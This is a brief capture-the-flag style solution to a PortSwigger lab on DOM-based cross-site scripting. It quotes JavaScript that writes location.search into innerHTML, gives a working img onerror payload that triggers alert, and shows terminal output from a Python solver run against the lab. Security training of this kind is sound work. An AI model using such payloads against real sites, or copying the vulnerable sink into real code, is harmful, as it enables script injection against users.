# Lab: DOM XSS in innerHTML sink using source location.search

### Instructions

This lab contains a DOM-based cross-site scripting vulnerability in the search blog functionality. It uses an `innerHTML` assignment, which changes the HTML contents of a `div` element, using data from `location.search`.

To solve this lab, perform a cross-site scripting attack that calls the `alert` function. 

### Solution

Using the search feature to look for items, we notice the following script in the source code:

```js
function doSearchQuery(query) {
    document.getElementById('searchMessage').innerHTML = query;
}
var query = (new URLSearchParams(window.location.search)).get('search');
if(query) {
    doSearchQuery(query);
}
```

We notice `innerHTML` being used here on our query.

Looking for payloads we can search:


```html
<img src='x' onerror='alert(test)'>
```

Which triggers an alert and marks the lab as solved.


### Python Solution

See `xss_04.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_04_dom_xss_in_innerhtml_sink_using_source_location.search]
└─$ python xss_04.py https://0a0400e6049c79c38387eb010037007e.web-security-academy.net/
[*] Performing XSS in innerHTML sink to trigger an alert
[+] Payload is: <img src='x' onerror='alert(test)'>
[+] Lab solved!
```